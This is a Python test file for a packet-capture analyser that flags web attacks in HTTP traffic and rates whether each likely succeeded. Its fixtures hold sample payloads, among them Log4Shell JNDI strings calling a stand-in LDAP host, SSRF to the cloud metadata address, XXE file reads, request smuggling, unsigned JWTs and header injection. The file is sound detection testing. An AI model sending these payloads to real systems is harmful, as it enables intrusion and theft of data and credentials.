import base64
import json

import pytest
from test_pcap_auto import A, B, pcap, talk_packets, tcp, udp

from lab.pcap_auto import analyze

NONE_TOKEN = base64.urlsafe_b64encode(json.dumps({"alg": "None"}).encode()).decode().rstrip("=") + ".eyJhIjoxfQ."


def ask(path="/", headers="", body="", method="GET"):
    return f"{method} {path} HTTP/1.1\r\nHost: t.test\r\n{headers}\r\n{body}".encode()


def answer(status="200 OK", headers="Content-Type: text/html\r\n", body=""):
    return f"HTTP/1.1 {status}\r\n{headers}Content-Length: {len(body)}\r\n\r\n{body}".encode()


def look(request, response=b"", more=()):
    return {f.title: f for f in analyze(pcap(talk_packets(request, response) + list(more))).findings}


@pytest.mark.parametrize("title,request_,reply,verdict", [
    ("공격 도구로 보낸 요청", ask(headers="User-Agent: sqlmap/1.8\r\n"), b"", ""),
    ("Log4Shell 시도 의심", ask(headers="User-Agent: ${jndi:ldap://6.6.6.6/a}\r\n"), b"", 1),
    ("Log4Shell 시도 의심", ask("/?q=$%7B$%7Blower:j%7Dndi:x%7D"), answer("403 No"), 2),
    ("HTTP 요청 밀수 의심", ask(headers="Content-Length: 5\r\nTransfer-Encoding: chunked\r\n", body="0\r\n\r\n", method="POST"), b"", 1),
    ("HTTP 요청 밀수 의심", ask(headers="Content-Length: 0\r\nContent-Length: 5\r\n", method="POST"), answer("400 Bad"), 2),
    ("서명 없는 JWT 사용", ask(headers=f"Authorization: Bearer {NONE_TOKEN}\r\n"), b"", 1),
    ("서버에게 내부 주소를 열게 하는 요청(SSRF) 의심", ask("/f?url=http://169.254.169.254/latest/"), b"", 1),
    ("서버에게 내부 주소를 열게 하는 요청(SSRF) 의심", ask("/f?url=http://169.254.169.254/"), answer(body="ami-id\nhostname"), 0),
    ("서버에게 내부 주소를 열게 하는 요청(SSRF) 의심", ask("/f?url=file:///etc/x"), b"", 1),
    ("입력한 다른 사이트로 이동시킴(오픈 리다이렉트)", ask("/go?next=https://evil.test/a"),
     answer("302 Found", "Location: https://evil.test/a\r\n"), 0),
    ("HTTP 헤더 주입 시도 의심", ask("/?lang=ko%0d%0aSet-Cookie:%20admin=1"), answer(headers="Set-Cookie: admin=1\r\n"), 0),
    ("HTTP 헤더 주입 시도 의심", ask("/?lang=ko%0aX-A:%201"), answer(), 1),
    ("NoSQL 인젝션 시도 의심", ask("/login?pw[$ne]=1"), b"", 1),
    ("NoSQL 인젝션 시도 의심", ask('/?body={"pw":{"$ne":""}}'), answer(), 1),
    ("프로토타입 오염 시도 의심", ask('/?s={"__proto__":{"a":1}}'), answer(), 1),
    ("LDAP 인젝션 시도 의심", ask("/?uid=admin)(uid=*"), answer("400 Bad"), 2),
    ("권한이 쿠키에 그대로 적혀 있음", ask(headers="Cookie: a=1; role=admin\r\n"), answer(), ""),
    ("권한을 정하는 값을 입력으로 보냄", ask("/me?name=a&is_admin=true"), answer(), 1),
    ("권한을 정하는 값을 입력으로 보냄", ask("/me?name=a&is_admin=true"), answer("403 No"), 2),
    ("XXE 시도 의심", ask(headers="Content-Type: text/xml\r\nContent-Length: 48\r\n", method="POST",
                       body='<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/a">]>'), answer(body="root:x:0:0:root"), 0),
    ("다른 사이트에 로그인한 화면을 열어 줌(CORS)", ask(headers="Origin: https://evil.test\r\n"),
     answer(headers="Access-Control-Allow-Origin: https://evil.test\r\nAccess-Control-Allow-Credentials: true\r\n"), ""),
    ("오류 화면이 내부 정보를 보여 줌", ask(), answer("500 E", body="<pre>Traceback (most recent call last)"), ""),
    ("폴더 목록이 공개됨", ask("/b/"), answer(body="<title>Index of /b</title>"), ""),
])
def test_finds(title, request_, reply, verdict):
    found = look(request_, reply)
    words = ("통했을 가능성 큼", "응답만으로는 알 수 없음", "막힌 것으로 보임")
    assert found[title].verdict == ("" if verdict == "" else words[verdict])


def test_changed_price():
    def buy(item, price, port):
        return talk_packets(ask(f"/buy?item={item}&price={price}"), answer(), sport=port)
    title = "같은 상품의 가격이 요청마다 다름"
    report = analyze(pcap(buy("tv", 900, 40001) + buy("tv", 1, 40002)))
    assert [f.verdict for f in report.findings if f.title == title] == ["응답만으로는 알 수 없음"]
    assert title not in str(analyze(pcap(buy("tv", 900, 40001) + buy("pc", 1, 40002) + buy("tv", 900, 40003))).findings)


def test_log4shell_that_worked():
    found = look(ask(headers="X-A: ${jndi:ldap://6.6.6.6:1389/a}\r\n"), answer(), [tcp(B, 40000, "6.6.6.6", 1389, 2, 0)])
    assert found["Log4Shell 시도 의심"].verdict == "통했을 가능성 큼"


@pytest.mark.parametrize("request_,reply", [
    (ask("/scan?url=http://t.test/a", "User-Agent: Mozilla/5.0\r\n"), answer(body="Traceback (most recent call last) 설명")),
    (ask("/?role=editor&log=1", "Cookie: level=3; admin=0123456789abcdef0123\r\n"), answer()),
    (ask("/?q=f(x)%20(y%20=%20proto)&t=(a)%20(b)"), answer()),
    (ask("/go?next=/home"), answer("302 Found", "Location: /home\r\n")),
    (ask("/?u=https://example.com/"), answer(headers="Access-Control-Allow-Origin: *\r\n")),
    (ask(headers="Origin: http://t.test\r\n"),
     answer(headers="Access-Control-Allow-Origin: http://t.test\r\nAccess-Control-Allow-Credentials: true\r\n")),
])
def test_normal_requests_are_quiet(request_, reply):
    assert look(request_, reply) == {}


def test_slowloris():
    raws = []
    for wait in range(3):
        raws += [tcp(A, 4000 + n, B, 80, 24, 1 + wait * 40, b"GET / HTTP/1.1\r\nX-aaaaaaaaaaaaaaaaaaaaa\r\n"[:40]) for n in range(25)]
    found = {f.title: f for f in analyze(pcap(raws, step=0.3)).findings}
    assert len(found["느린 연결 공격(Slowloris) 의심"].frames) == 25
    assert "느린 연결 공격(Slowloris) 의심" not in {f.title for f in analyze(pcap(raws, step=0.01)).findings}


def test_large_upload_and_quic():
    raws = [tcp(A, 5000, "8.8.8.8", 443, 24, 1 + n * 50000, b"\x55" * 50000) for n in range(101)]
    assert "밖으로 많은 자료가 나감" in {f.title for f in analyze(pcap(raws)).findings}
    assert "QUIC" in analyze(pcap([udp(A, 5000, "8.8.8.8", 443, b"\xc3" + b"\0" * 1250)])).notes[0]
    assert analyze(pcap(raws[:2])).notes == []
